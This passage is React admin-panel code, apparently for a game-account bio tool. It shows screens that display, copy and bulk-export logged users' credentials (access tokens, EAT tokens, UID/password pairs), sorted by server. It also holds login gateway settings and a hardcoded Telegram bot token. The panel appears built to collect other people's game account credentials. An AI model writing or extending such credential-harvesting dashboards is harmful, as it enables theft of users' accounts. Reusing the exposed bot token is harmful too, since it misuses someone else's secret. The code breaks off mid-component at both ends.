                          <p className="font-bold text-brand mt-0.5">{selectedLog.region}</p>
                        </div>
                        <div className="p-3 bg-bg border border-border rounded-xl">
                          <p className="text-[9px] font-black uppercase text-text-muted">Token Type</p>
                          <p className="font-bold text-text-main mt-0.5">{selectedLog.tokenType}</p>
                        </div>
                        <div className="p-3 bg-bg border border-border rounded-xl col-span-2">
                          <p className="text-[9px] font-black uppercase text-text-muted">Timestamp</p>
                          <p className="text-text-main mt-0.5">{new Date(selectedLog.timestamp).toLocaleString()}</p>
                        </div>
                      </div>

                      <div className="space-y-1.5 flex-1 min-h-0 flex flex-col">
                        <div className="flex items-center justify-between">
                          <label className="text-[10px] font-black uppercase text-text-muted tracking-wider">Complete Payload</label>
                          <button
                            onClick={() => copyToClipboard(JSON.stringify(selectedLog.credentials, null, 2), 'modal')}
                            className="text-[10px] font-bold text-brand hover:underline flex items-center gap-1"
                          >
                            {copiedId === 'modal' ? <Check className="w-3 h-3 text-green-500" /> : <Copy className="w-3 h-3" />}
                            Copy Raw JSON
                          </button>
                        </div>
                        <pre className="flex-1 bg-bg border border-border rounded-xl p-3 text-xs font-mono overflow-auto custom-scrollbar text-text-main">
                          {JSON.stringify(selectedLog.credentials, null, 2)}
                        </pre>
                      </div>

                      <div className="flex justify-end gap-2 pt-2">
                        <button
                          onClick={() => setSelectedLog(null)}
                          className="px-5 py-2.5 bg-surface border border-border rounded-xl text-xs font-bold hover:bg-bg transition-colors"
                        >
                          Close
                        </button>
                        <button
                          onClick={() => {
                            deleteLog(selectedLog.id);
                          }}
                          className="px-5 py-2.5 bg-red-600 text-white rounded-xl text-xs font-bold hover:bg-red-700 transition-colors"
                        >
                          Delete Record
                        </button>
                      </div>
                    </motion.div>
                  </div>
                )}
              </AnimatePresence>

              {/* EXPORT USER DATA JSON MODAL */}
              <AnimatePresence>
                {isExportModalOpen && (
                  <div className="fixed inset-0 z-50 flex items-center justify-center p-4 bg-black/60 backdrop-blur-md">
                    <motion.div
                      initial={{ opacity: 0, scale: 0.95, y: 10 }}
                      animate={{ opacity: 1, scale: 1, y: 0 }}
                      exit={{ opacity: 0, scale: 0.95, y: 10 }}
                      className="bg-surface border border-border rounded-3xl max-w-lg w-full p-6 shadow-2xl space-y-5"
                    >
                      <div className="flex items-center justify-between border-b border-border pb-4">
                        <div className="flex items-center gap-3">
                          <div className="p-2.5 bg-brand/10 border border-brand/20 rounded-2xl text-brand">
                            <Download className="w-5 h-5" />
                          </div>
                          <div>
                            <h3 className="text-base font-black text-text-main">Export User Data (JSON)</h3>
                            <p className="text-xs text-text-muted">Select servers & token types to download</p>
                          </div>
                        </div>
                        <button
                          onClick={() => setIsExportModalOpen(false)}
                          className="p-1.5 rounded-xl border border-border hover:bg-bg text-text-muted hover:text-text-main transition-colors"
                        >
                          <X className="w-4 h-4" />
                        </button>
                      </div>

                      {/* Server / Region Selection */}
                      <div className="space-y-2">
                        <label className="text-xs font-black uppercase tracking-wider text-text-muted flex items-center gap-1.5">
                          <Globe className="w-3.5 h-3.5 text-brand" />
                          1. Select Server / Region:
                        </label>
                        <div className="grid grid-cols-3 sm:grid-cols-4 gap-1.5 max-h-36 overflow-y-auto p-1.5 bg-bg/50 border border-border rounded-2xl custom-scrollbar">
                          <button
                            onClick={() => setExportRegion('all')}
                            className={`px-2.5 py-1.5 rounded-xl text-[11px] font-black uppercase transition-all ${
                              exportRegion === 'all'
                                ? 'bg-brand text-white shadow-sm'
                                : 'bg-surface border border-border text-text-muted hover:text-text-main'
                            }`}
                          >
                            All Servers
                          </button>
                          {availableLogRegions.map((reg) => (
                            <button
                              key={reg}
                              onClick={() => setExportRegion(reg)}
                              className={`px-2.5 py-1.5 rounded-xl text-[11px] font-black uppercase transition-all ${
                                exportRegion === reg
                                  ? 'bg-brand text-white shadow-sm'
                                  : 'bg-surface border border-border text-text-muted hover:text-text-main'
                              }`}
                            >
                              {reg}
                            </button>
                          ))}
                        </div>
                      </div>

                      {/* Token Type Selection */}
                      <div className="space-y-2">
                        <label className="text-xs font-black uppercase tracking-wider text-text-muted flex items-center gap-1.5">
                          <Key className="w-3.5 h-3.5 text-brand" />
                          2. Select Token Type:
                        </label>
                        <div className="grid grid-cols-2 sm:grid-cols-4 gap-2">
                          {[
                            { id: 'all', label: 'All Tokens' },
                            { id: 'eat', label: 'EAT Token' },
                            { id: 'access_token', label: 'Access Token' },
                            { id: 'uid_pw', label: 'UID / Password' }
                          ].map((t) => (
                            <button
                              key={t.id}
                              onClick={() => setExportTokenType(t.id)}
                              className={`px-2.5 py-2 rounded-xl text-[11px] font-black uppercase transition-all ${
                                exportTokenType === t.id
                                  ? 'bg-brand text-white shadow-sm'
                                  : 'bg-surface border border-border text-text-muted hover:text-text-main'
                              }`}
                            >
                              {t.label}
                            </button>
                          ))}
                        </div>
                      </div>

                      {/* Format / Organization */}
                      <div className="space-y-2">
                        <label className="text-xs font-black uppercase tracking-wider text-text-muted flex items-center gap-1.5">
                          <Layers className="w-3.5 h-3.5 text-brand" />
                          3. Export File Structure:
                        </label>
                        <div className="grid grid-cols-2 gap-2">
                          <button
                            onClick={() => setExportFormat('flat')}
                            className={`p-3 rounded-2xl border text-left transition-all ${
                              exportFormat === 'flat'
                                ? 'bg-brand/10 border-brand text-brand'
                                : 'bg-surface border-border text-text-muted hover:text-text-main'
                            }`}
                          >
                            <p className="text-xs font-black uppercase">Selected Flat List</p>
                            <p className="text-[10px] opacity-80 mt-0.5">Simple JSON array of records</p>
                          </button>
                          <button
                            onClick={() => setExportFormat('organized')}
                            className={`p-3 rounded-2xl border text-left transition-all ${
                              exportFormat === 'organized'
                                ? 'bg-brand/10 border-brand text-brand'
                                : 'bg-surface border-border text-text-muted hover:text-text-main'
                            }`}
                          >
                            <p className="text-xs font-black uppercase">Organized by Server</p>
                            <p className="text-[10px] opacity-80 mt-0.5">Separated by Server & Token</p>
                          </button>
                        </div>
                      </div>

                      {/* Summary Banner */}
                      <div className="p-3 bg-bg border border-border rounded-2xl flex items-center justify-between text-xs">
                        <span className="text-text-muted font-medium">Matching Data Entries:</span>
                        <span className="font-mono font-black text-brand text-sm">
                          {logs.filter(log => {
                            const logRegion = (log.region || 'BD').toUpperCase();
                            const logType = log.tokenType || 'access_token';
                            if (exportRegion !== 'all' && logRegion !== exportRegion.toUpperCase()) return false;
                            if (exportTokenType !== 'all' && logType !== exportTokenType) return false;
                            return true;
                          }).length} records
                        </span>
                      </div>

                      {/* Actions */}
                      <div className="flex items-center gap-3 pt-2">
                        <button
                          onClick={() => setIsExportModalOpen(false)}
                          className="flex-1 py-2.5 bg-bg border border-border text-text-muted hover:text-text-main font-bold text-xs uppercase rounded-xl transition-all"
                        >
                          Cancel
                        </button>
                        <button
                          onClick={executeExport}
                          className="flex-1 py-2.5 bg-brand text-white font-black text-xs uppercase tracking-wider rounded-xl shadow-lg shadow-brand/20 hover:opacity-90 transition-all flex items-center justify-center gap-2"
                        >
                          <Download className="w-4 h-4" />
                          Download JSON
                        </button>
                      </div>
                    </motion.div>
                  </div>
                )}
              </AnimatePresence>
            </motion.div>
          )}

          {/* TAB 3: CONFIGURATIONS */}
          {activeCategory === 'configs' && (
            <motion.div key="configs" initial={{ opacity: 0, y: 15 }} animate={{ opacity: 1, y: 0 }} exit={{ opacity: 0, y: -15 }} className="space-y-8">
              <section className="bg-surface border border-border rounded-2xl p-6 shadow-sm space-y-6">
                <div className="flex items-center justify-between">
                  <h3 className="text-xs font-black uppercase text-brand tracking-widest flex items-center gap-2">
                    <Layers className="w-4 h-4" /> Global Cluster Parameters
                  </h3>
                  <span className="text-[10px] font-mono text-text-muted">Updated locally until synced</span>
                </div>

                <div className="grid grid-cols-1 sm:grid-cols-2 gap-4">
                  <div className="space-y-1.5 sm:col-span-2">
                    <label className="text-[10px] font-black uppercase text-text-muted tracking-wider flex items-center gap-1.5">
                      <Youtube className="w-3.5 h-3.5 text-red-500" /> Tutorial Video URL (YouTube)
                    </label>
                    <input 
                      type="text" 
                      value={localConfig.videoUrl || ""} 
                      onChange={(e) => setLocalConfig({ ...localConfig, videoUrl: e.target.value })} 
                      placeholder="https://youtube.com/shorts/..."
                      className="w-full bg-bg border border-border rounded-xl px-4 py-2.5 text-[11px] font-mono focus:border-brand outline-none" 
                    />
                  </div>
                  <div className="space-y-1.5">
                    <label className="text-[10px] font-black uppercase text-text-muted tracking-wider">Release Version ID</label>
                    <input 
                      type="text" 
                      value={localConfig.releaseVersion} 
                      onChange={(e) => setLocalConfig({ ...localConfig, releaseVersion: e.target.value })} 
                      className="w-full bg-bg border border-border rounded-xl px-4 py-2.5 text-xs font-bold focus:border-brand outline-none" 
                    />
                  </div>
                  <div className="space-y-1.5">
                    <label className="text-[10px] font-black uppercase text-text-muted tracking-wider">Build Logic Code</label>
                    <input 
                      type="text" 
                      value={localConfig.versionCode} 
                      onChange={(e) => setLocalConfig({ ...localConfig, versionCode: e.target.value })} 
                      className="w-full bg-bg border border-border rounded-xl px-4 py-2.5 text-xs font-bold focus:border-brand outline-none" 
                    />
                  </div>
                </div>

                <div className="grid grid-cols-1 sm:grid-cols-2 gap-4">
                  <div className="space-y-1.5">
                    <label className="text-[10px] font-black uppercase text-text-muted tracking-wider">Master Gateway (T1)</label>
                    <input 
                      type="text" 
                      value={localConfig.majorLoginUrl1} 
                      onChange={(e) => setLocalConfig({ ...localConfig, majorLoginUrl1: e.target.value })} 
                      className="w-full bg-bg border border-border rounded-xl px-4 py-2.5 text-[11px] font-mono focus:border-brand outline-none" 
                    />
                  </div>
                  <div className="space-y-1.5">
                    <label className="text-[10px] font-black uppercase text-text-muted tracking-wider">Shadow Gateway (T2)</label>
                    <input 
                      type="text" 
                      value={localConfig.majorLoginUrl2} 
                      onChange={(e) => setLocalConfig({ ...localConfig, majorLoginUrl2: e.target.value })} 
                      className="w-full bg-bg border border-border rounded-xl px-4 py-2.5 text-[11px] font-mono focus:border-brand outline-none" 
                    />
                  </div>
                </div>
              </section>

              <section className="bg-surface border border-border rounded-2xl p-6 shadow-sm">
                <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-4 mb-6">
                  <div>
                    <h3 className="text-xs font-black uppercase text-brand tracking-widest">Regional Gateways &amp; Endpoints</h3>
                    <p className="text-[11px] text-text-muted mt-0.5">Configure target region endpoints and login modes</p>
                  </div>
                  <button 
                    onClick={() => setIsAddingRegion(true)} 
                    className="px-4 py-2 bg-brand/10 text-brand text-xs font-black uppercase tracking-wider rounded-xl hover:bg-brand hover:text-white transition-all flex items-center gap-2 self-start sm:self-auto"
                  >
                    <Plus className="w-4 h-4" />
                    New Region
                  </button>
                </div>

                <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
                  {localConfig.regions.map(r => (
                    <div key={r.code} className="bg-bg border border-border rounded-2xl p-4 space-y-3 relative group hover:border-brand/40 transition-colors">
                      <div className="flex items-center justify-between">
                        <div className="flex items-center gap-3">
                          <span className="text-2xl">{r.flag}</span>
                          <div>
                            <p className="text-[9px] font-black text-text-muted uppercase tracking-wider">{r.code}</p>
                            <h4 className="text-sm font-black uppercase tracking-tight">{r.name}</h4>
                          </div>
                        </div>
                        <div className="flex items-center gap-1">
                          <button 
                            onClick={() => setEditingRegion(r)}
                            className="p-2 text-text-muted hover:text-brand hover:bg-brand/10 rounded-xl transition-all"
                            title="Edit Region"
                          >
                            <Edit2 className="w-4 h-4" />
                          </button>
                          <button 
                            onClick={() => removeRegion(r.code)}
                            className="p-2 text-text-muted hover:text-red-500 hover:bg-red-500/10 rounded-xl transition-all"
                            title="Delete Region"
                          >
                            <Trash2 className="w-4 h-4" />
                          </button>
                        </div>
                      </div>

                      <div className="space-y-2">
                        <div className="flex items-center justify-between">
                          <label className="text-[9px] font-black uppercase text-text-muted tracking-wider">Login Types</label>
                          <div className="flex gap-3">
                            {['type1', 'type2'].map(type => (
                              <label key={type} className="flex items-center gap-1.5 cursor-pointer">
                                <input 
                                  type="checkbox"
                                  checked={(localConfig.regionMajorUrls[r.code] || []).includes(type)}
                                  onChange={(e) => {
                                    const current = localConfig.regionMajorUrls[r.code] || [];
                                    const next = e.target.checked ? [...current, type] : current.filter(t => t !== type);
                                    setLocalConfig({ ...localConfig, regionMajorUrls: { ...localConfig.regionMajorUrls, [r.code]: next } });
                                  }}
                                  className="w-3.5 h-3.5 accent-brand rounded"
                                />
                                <span className="text-[9px] font-black text-text-muted uppercase">{type === 'type1' ? 'T1' : 'T2'}</span>
                              </label>
                            ))}
                          </div>
                        </div>
                        <div className="relative">
                          <input 
                            type="text" 
                            value={localConfig.regionUrls[r.code] || ''} 
                            onChange={(e) => updateRegionUrl(r.code, e.target.value)} 
                            className="w-full bg-surface border border-border rounded-xl px-3 py-2 text-[11px] font-mono focus:border-brand outline-none transition-all"
                            placeholder="https://client.ggpolarbear.com/..."
                          />
                        </div>
                      </div>
                    </div>
                  ))}
                </div>
              </section>

              {/* Region Modals */}
              <AnimatePresence>
                {(editingRegion || isAddingRegion) && (
                  <RegionModal 
                    region={editingRegion} 
                    onClose={() => { setEditingRegion(null); setIsAddingRegion(false); }}
                    onSave={(updated, oldCode) => {
                      if (editingRegion) saveEditedRegion(updated, oldCode!);
                      else saveNewRegion(updated, (updated as any).endpoint || '');
                    }}
                    isNew={isAddingRegion}
                  />
                )}
              </AnimatePresence>
            </motion.div>
          )}

          {/* TAB 4: SECURITY & BOT */}
          {activeCategory === 'security' && (
            <motion.div key="security" initial={{ opacity: 0, y: 15 }} animate={{ opacity: 1, y: 0 }} exit={{ opacity: 0, y: -15 }} className="max-w-4xl mx-auto space-y-6">
              {/* Bot Info Banner */}
              <div className="bg-surface border border-border rounded-3xl p-6 md:p-8 space-y-6 shadow-sm">
                <div className="flex flex-col sm:flex-row items-center gap-4 text-center sm:text-left">
                  <div className="w-14 h-14 bg-brand/10 rounded-2xl flex items-center justify-center text-brand shrink-0">
                    <Shield className="w-7 h-7" />
                  </div>
                  <div>
                    <h3 className="text-xl font-black uppercase tracking-tight">Security &amp; Telegram 2FA Integration</h3>
                    <p className="text-text-muted text-xs mt-1">
                      Multi-Admin 2FA Authorization: All registered Admin Chat IDs automatically receive real-time login verification codes, security alerts, and test pings.
                    </p>
                  </div>
                </div>

                {/* Bot Credentials Box */}
                <div className="grid grid-cols-1 md:grid-cols-2 gap-4 text-left">
                  <div className="p-4 bg-bg border border-border rounded-2xl space-y-1">
                    <p className="text-[9px] font-black uppercase text-text-muted tracking-widest">Telegram Bot Token</p>
                    <p className="text-xs font-mono text-brand truncate font-bold">8983826286:AAG-xuuRGsU_UD4VB8zpQy159hgCACguuYo</p>
                  </div>
                  <div className="p-4 bg-bg border border-border rounded-2xl space-y-1">
                    <p className="text-[9px] font-black uppercase text-text-muted tracking-widest">Admin Username &amp; Access</p>
                    <p className="text-xs font-mono text-text-main font-bold">X-KUFA &bull; 2FA Secured</p>
                  </div>
                </div>
              </div>

              {/* Authorized Admin Chat IDs Management Section */}
              <div className="bg-surface border border-border rounded-3xl p-6 md:p-8 space-y-6 shadow-sm">
                <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-4 border-b border-border/60 pb-5">
                  <div>
                    <div className="flex items-center gap-2">
                      <Users className="w-5 h-5 text-brand" />
                      <h3 className="text-sm font-black uppercase tracking-wider">Authorized Admin Chat IDs</h3>
                      <span className="px-2 py-0.5 rounded-full bg-brand/10 text-brand text-[10px] font-mono font-bold">
                        {adminChatIds.length} Active
                      </span>
                    </div>
                    <p className="text-[11px] text-text-muted mt-1">
                      Add and manage other administrators who can receive 2FA verification codes and control the panel.
                    </p>
                  </div>
                </div>

                {/* Notice message */}
                {chatIdNotice && (
                  <motion.div 
                    initial={{ opacity: 0, y: -5 }} 
                    animate={{ opacity: 1, y: 0 }} 
                    className={`p-3.5 rounded-xl border text-xs font-medium flex items-center gap-2 ${
                      chatIdNotice.success 
                        ? 'bg-emerald-500/10 border-emerald-500/20 text-emerald-600 dark:text-emerald-400' 
                        : 'bg-red-500/10 border-red-500/20 text-red-500'
                    }`}
                  >
                    {chatIdNotice.success ? <CheckCircle2 className="w-4 h-4 shrink-0" /> : <AlertCircle className="w-4 h-4 shrink-0" />}
                    <span>{chatIdNotice.text}</span>
                  </motion.div>
                )}

                {/* Add New Chat ID Form */}
                <form onSubmit={handleAddChatId} className="flex flex-col sm:flex-row gap-3">
                  <div className="relative flex-1">
                    <Hash className="absolute left-3.5 top-1/2 -translate-y-1/2 w-4 h-4 text-text-muted" />
                    <input
                      type="text"
                      value={newChatIdInput}
                      onChange={(e) => setNewChatIdInput(e.target.value)}
                      placeholder="Enter new Telegram Chat ID (e.g. 7866166743 or another admin's ID)"
                      className="w-full bg-bg border border-border rounded-xl pl-10 pr-4 py-2.5 text-xs font-mono font-medium focus:outline-none focus:border-brand transition-all"
                    />
                  </div>
                  <button
                    type="submit"
                    disabled={chatIdLoading || !newChatIdInput.trim()}
                    className="px-5 py-2.5 bg-brand text-white rounded-xl text-xs font-black uppercase tracking-wider hover:opacity-90 disabled:opacity-50 transition-all flex items-center justify-center gap-2 shrink-0 cursor-pointer shadow-sm"
                  >
                    {chatIdLoading ? <Loader2 className="w-4 h-4 animate-spin" /> : <Plus className="w-4 h-4" />}
                    Add Admin Chat ID
                  </button>
                </form>

                {/* Registered Chat IDs List */}
                <div className="space-y-2.5">
                  <p className="text-[10px] font-black uppercase tracking-widest text-text-muted">Currently Registered Admin IDs ({adminChatIds.length})</p>
                  <div className="grid grid-cols-1 sm:grid-cols-2 gap-3">
                    {adminChatIds.map((chatId, idx) => {
                      const isPrimary = idx === 0;
                      return (
                        <div 
                          key={chatId}
                          className="p-3.5 bg-bg border border-border/80 rounded-2xl flex items-center justify-between gap-3 group hover:border-brand/40 transition-all"
                        >
                          <div className="flex items-center gap-3 min-w-0">
                            <div className="w-9 h-9 rounded-xl bg-brand/10 text-brand flex items-center justify-center shrink-0">
                              <User className="w-4 h-4" />
                            </div>
                            <div className="min-w-0">
                              <div className="flex items-center gap-1.5">
                                <span className="text-xs font-mono font-bold text-text-main truncate">
                                  {chatId}
                                </span>
                                {isPrimary ? (
                                  <span className="px-1.5 py-0.2 bg-emerald-500/10 text-emerald-600 dark:text-emerald-400 text-[9px] font-black uppercase rounded">
                                    Primary
                                  </span>
                                ) : (
                                  <span className="px-1.5 py-0.2 bg-blue-500/10 text-blue-500 text-[9px] font-black uppercase rounded">
                                    Co-Admin
                                  </span>
                                )}
                              </div>
                              <p className="text-[10px] text-text-muted font-medium mt-0.5">
                                Receives 2FA login codes
                              </p>
                            </div>
                          </div>

                          <div className="flex items-center gap-1 shrink-0">
                            <button
                              onClick={() => {
                                navigator.clipboard.writeText(chatId);
                                setCopiedChatId(chatId);
                                setTimeout(() => setCopiedChatId(null), 2000);
                              }}
                              className="p-2 text-text-muted hover:text-brand hover:bg-brand/10 rounded-lg transition-all cursor-pointer"
                              title="Copy Chat ID"
                            >
                              {copiedChatId === chatId ? <Check className="w-3.5 h-3.5 text-emerald-500" /> : <Copy className="w-3.5 h-3.5" />}
                            </button>
                            <button
                              onClick={() => handleRemoveChatId(chatId)}
                              disabled={chatIdLoading}
                              className="p-2 text-text-muted hover:text-red-500 hover:bg-red-500/10 rounded-lg transition-all cursor-pointer"
                              title="Remove Admin Chat ID"
                            >
                              <Trash2 className="w-3.5 h-3.5" />
                            </button>
                          </div>
                        </div>
                      );
                    })}
                  </div>
                </div>

                {/* Helpful Instruction Box for how others can find their Chat ID */}
                <div className="p-4 bg-bg/70 border border-border/80 rounded-2xl text-left space-y-2">
                  <div className="flex items-center gap-2 text-xs font-bold text-text-main">
                    <Info className="w-4 h-4 text-brand" />
                    <span>How to find another user's Telegram Chat ID:</span>
                  </div>
                  <ol className="text-xs text-text-muted space-y-1.5 list-decimal list-inside font-medium leading-relaxed pl-1">
                    <li>Ask the user you want to add to send <code className="text-brand font-mono font-bold">/start</code> to your Telegram bot, or message <code className="text-brand font-mono">@userinfobot</code> to view their <strong className="text-text-main">Chat ID (e.g. 123456789)</strong>.</li>
                    <li>The bot will automatically display their Chat ID.</li>
                    <li>Copy that Chat ID, paste it into the input box above, and click <strong className="text-brand">"Add Admin Chat ID"</strong>.</li>
                    <li>Once added, they will receive all 2FA login verification codes and security alerts instantly!</li>
                  </ol>
                </div>

                {/* Telegram Verification Test Action */}
                <div className="p-5 bg-brand/5 border border-brand/20 rounded-2xl text-left space-y-3">
                  <div className="flex items-center justify-between">
                    <h4 className="text-xs font-black uppercase text-brand tracking-wider flex items-center gap-2">
                      <Send className="w-4 h-4" /> Broadcast Test Alert to All Admins
                    </h4>
                    <span className="text-[10px] font-bold text-green-500 flex items-center gap-1">
                      <span className="w-1.5 h-1.5 rounded-full bg-green-500 animate-pulse" /> Bot Active
                    </span>
                  </div>
                  <p className="text-xs text-text-muted">
                    Clicking the button below will send a test notification ping simultaneously to all {adminChatIds.length} authorized admins on Telegram.
                  </p>

                  {botTestMessage && (
                    <motion.div 
                      initial={{ opacity: 0, y: -5 }} 
                      animate={{ opacity: 1, y: 0 }} 
                      className={`p-3 rounded-xl border text-xs font-medium flex items-center gap-2 ${
                        botTestMessage.success 
                          ? 'bg-emerald-500/10 border-emerald-500/20 text-emerald-600 dark:text-emerald-400' 
                          : 'bg-red-500/10 border-red-500/20 text-red-500'
                      }`}
                    >
                      {botTestMessage.success ? <CheckCircle2 className="w-4 h-4 shrink-0" /> : <AlertCircle className="w-4 h-4 shrink-0" />}
                      <span>{botTestMessage.text}</span>
                    </motion.div>
                  )}

                  <button
                    onClick={handleTestBot}
                    disabled={botTestLoading}
                    className="px-6 py-3 bg-brand text-white font-black uppercase text-xs tracking-wider rounded-xl shadow-lg shadow-brand/20 hover:opacity-90 disabled:opacity-50 transition-all flex items-center gap-2 cursor-pointer"
                  >
                    {botTestLoading ? <Loader2 className="w-4 h-4 animate-spin" /> : <Send className="w-4 h-4" />}
                    Broadcast Test Alert Now ({adminChatIds.length} Admins)
                  </button>
                </div>
              </div>
            </motion.div>
          )}
        </AnimatePresence>
      </main>
    </div>
  );
}

function RegionModal({ 
  region, 
  onClose, 
  onSave, 
  isNew 
}: { 
  region: typeof DEFAULT_REGIONS[0] | null, 
  onClose: () => void, 
  onSave: (updated: typeof DEFAULT_REGIONS[0], oldCode?: string) => void,
  isNew?: boolean
}) {
  const [code, setCode] = useState(region?.code || '');
  const [name, setName] = useState(region?.name || '');
  const [flag, setFlag] = useState(region?.flag || '');
  const [endpoint, setEndpoint] = useState('');

  return (
    <motion.div 
      initial={{ opacity: 0 }}
      animate={{ opacity: 1 }}
      exit={{ opacity: 0 }}
      className="fixed inset-0 z-[60] flex items-center justify-center p-6 bg-bg/80 backdrop-blur-md"
    >
      <motion.div 
        initial={{ scale: 0.9, opacity: 0, y: 20 }}
        animate={{ scale: 1, opacity: 1, y: 0 }}
        exit={{ scale: 0.9, opacity: 0, y: 20 }}
        className="w-full max-w-lg bg-surface border border-border rounded-3xl p-8 shadow-2xl space-y-6"
      >
        <div className="flex items-center justify-between">
          <div className="flex items-center gap-3">
            <div className="w-12 h-12 bg-brand/10 text-brand rounded-2xl flex items-center justify-center font-black text-xl">
              {flag || '?'}
            </div>
            <div>
              <h3 className="text-xl font-black uppercase tracking-tight">{isNew ? 'New Region Cluster' : 'Edit Region Cluster'}</h3>
              <p className="text-text-muted text-[10px] font-bold uppercase tracking-widest">Update regional gateway parameters</p>
            </div>
          </div>
          <button onClick={onClose} className="p-2 text-text-muted hover:text-brand transition-all">
            <X className="w-6 h-6" />
          </button>
        </div>

        <div className="grid grid-cols-2 gap-4">
          <div className="space-y-1">
            <label className="text-[10px] font-black uppercase text-text-muted px-1">Region Code</label>
            <input 
              type="text" 
              value={code}
              onChange={(e) => setCode(e.target.value.toUpperCase())}
              className="w-full bg-bg border border-border rounded-xl px-4 py-3 text-sm font-bold focus:outline-none focus:border-brand"
              placeholder="e.g. KR"
            />
          </div>
          <div className="space-y-1">
            <label className="text-[10px] font-black uppercase text-text-muted px-1">Cluster Name</label>
            <input 
              type="text" 
              value={name}
              onChange={(e) => setName(e.target.value)}
              className="w-full bg-bg border border-border rounded-xl px-4 py-3 text-sm font-bold focus:outline-none focus:border-brand"
              placeholder="e.g. Korea"
            />
          </div>
        </div>

        <div className="space-y-1">
          <label className="text-[10px] font-black uppercase text-text-muted px-1">Visual Flag (Emoji)</label>
          <input 
            type="text" 
            value={flag}
            onChange={(e) => setFlag(e.target.value)}
            className="w-full bg-bg border border-border rounded-xl px-4 py-3 text-sm focus:outline-none focus:border-brand"
            placeholder="🇰🇷"
          />
        </div>

        {isNew && (
          <div className="space-y-1">
            <label className="text-[10px] font-black uppercase text-text-muted px-1">Initial Endpoint URL</label>
            <input 
              type="text" 
              value={endpoint}
              onChange={(e) => setEndpoint(e.target.value)}
              className="w-full bg-bg border border-border rounded-xl px-4 py-3 text-[10px] font-mono focus:outline-none focus:border-brand"
              placeholder="https://..."
            />
          </div>
        )}

        <div className="pt-4 flex gap-3">
          <button 
            onClick={onClose}
            className="flex-1 py-4 bg-surface border border-border text-text-muted font-black uppercase tracking-widest rounded-2xl hover:bg-bg transition-all"
          >
            Cancel
          </button>
          <button 
            onClick={() => onSave({ code, name, flag }, region?.code)}
            className="flex-2 py-4 bg-brand text-white font-black uppercase tracking-[0.2em] rounded-2xl shadow-lg shadow-brand/20 hover:opacity-90 transition-all"
          >
            {isNew ? 'Initialize Cluster' : 'Save Cluster'}
          </button>
        </div>
      </motion.div>
    </motion.div>
  );
}

const BioPreview = React.memo(({ text, className = "" }: { text: string; className?: string }) => {
  const parsed = useMemo(() => {
    if (!text) return [];
    const parts = text.split(/(\[[a-fA-F0-9]{6}\]|\[b\]|\[i\]|\[u\]|\[s\])/gi);
    let isBold = false;
    let isItalic = false;
    let isUnderline = false;
    let isStrikethrough = false;
    let currentColor = "";

    return parts
      .map((part, i) => {
        if (!part) return null;
        const lowPart = part.toLowerCase();
        
        if (lowPart === "[b]") { isBold = true; return null; }
        if (lowPart === "[i]") { isItalic = true; return null; }
        if (lowPart === "[u]") { isUnderline = true; return null; }
        if (lowPart === "[s]") { isStrikethrough = true; return null; }
        
        const colorMatch = part.match(/\[([a-fA-F0-9]{6})\]/i);
        if (colorMatch) {
          currentColor = `#${colorMatch[1]}`;
          return null;
        }

        return (
          <span 
            key={i} 
            style={{ 
              color: currentColor || 'inherit', 
              fontWeight: isBold ? 'bold' : 'normal',
              fontStyle: isItalic ? 'italic' : 'normal',
              textDecoration: `${isUnderline ? 'underline' : ''} ${isStrikethrough ? 'line-through' : ''}`.trim() || 'none',
              textAlign: 'left',
              display: 'inline',
              width: 'auto'
            }}
          >
            {part}
          </span>
        );
      })
      .filter((p) => p !== null);
  }, [text]);

  const fontSize = useMemo(() => {
    const len = text.length;
    if (len > 200) return "text-[10px]";
    if (len > 140) return "text-[11px]";
    if (len > 80) return "text-[12px]";
    return "text-sm";
  }, [text]);

  return (
    <div className={`bg-bg border border-border rounded-2xl p-6 h-[120px] flex items-start justify-start break-words whitespace-pre-wrap font-sans shadow-inner transition-all text-text-main ${className}`}>
      {parsed.length > 0 ? (
        <div className={`leading-tight w-full text-left overflow-hidden h-full flex items-start justify-start ${fontSize}`}>
          <div className="max-h-full w-full">
            {parsed}
          </div>
        </div>
      ) : (
        <span className="text-text-muted/60 italic font-medium text-sm">Signature rendering...</span>
      )}
    </div>
  );
});

interface LivePlayerProfile {
  jwt?: string;
  accountId?: string;
  region?: string;
  profileImageUrl?: string;
  nickname?: string;
  signature?: string;
  decoded?: any;
  loading: boolean;
  error?: string | null;
}

// About Modal Component
function AboutModal({
  isOpen,
  onClose,
  config
}: {
  isOpen: boolean;
  onClose: () => void;
  config: typeof DEFAULT_CONFIG;
}) {
  const [activeTab, setActiveTab] = useState<'servers' | 'systems' | 'guide'>('servers');
  const [serverSearch, setServerSearch] = useState('');

  const allRegions = config.regions || DEFAULT_REGIONS;

  const filteredRegions = useMemo(() => {
    if (!serverSearch.trim()) return allRegions;
    const q = serverSearch.toLowerCase();
    return allRegions.filter(
      r => r.name.toLowerCase().includes(q) || r.code.toLowerCase().includes(q)
    );
  }, [allRegions, serverSearch]);

  if (!isOpen) return null;

  return (
    <AnimatePresence>
      <div className="fixed inset-0 z-50 flex items-center justify-center p-4 sm:p-6 overflow-y-auto">
        <motion.div 
          initial={{ opacity: 0 }}
          animate={{ opacity: 1 }}
          exit={{ opacity: 0 }}
          onClick={onClose}
          className="fixed inset-0 bg-black/70 backdrop-blur-sm transition-opacity"
        />

        <motion.div 
          initial={{ opacity: 0, scale: 0.95, y: 15 }}
          animate={{ opacity: 1, scale: 1, y: 0 }}
          exit={{ opacity: 0, scale: 0.95, y: 15 }}
          className="relative w-full max-w-3xl bg-surface border border-border rounded-3xl shadow-2xl overflow-hidden z-10 my-8 flex flex-col max-h-[90vh]"
        >
          {/* Header */}
          <div className="px-6 py-5 border-b border-border/80 flex items-center justify-between bg-bg/50">
            <div className="flex items-center gap-3">
              <div className="w-10 h-10 rounded-2xl bg-brand/10 text-brand flex items-center justify-center border border-brand/20">
                <Info className="w-5 h-5" />
              </div>
              <div>
                <h3 className="text-base font-black text-text-main uppercase tracking-tight">
                  About Garena Long Bio
                </h3>
              </div>
            </div>

            <button 
              onClick={onClose}
              className="p-2 rounded-xl text-text-muted hover:text-text-main hover:bg-surface border border-transparent hover:border-border transition-all cursor-pointer"
            >
              <X className="w-5 h-5" />
            </button>
          </div>

          {/* Navigation Tabs */}
          <div className="flex border-b border-border/70 px-6 bg-surface shrink-0 gap-2 overflow-x-auto scrollbar-none">
            <button
              onClick={() => setActiveTab('servers')}
              className={`flex items-center gap-2 py-3 px-3 border-b-2 text-xs font-bold transition-all whitespace-nowrap cursor-pointer ${
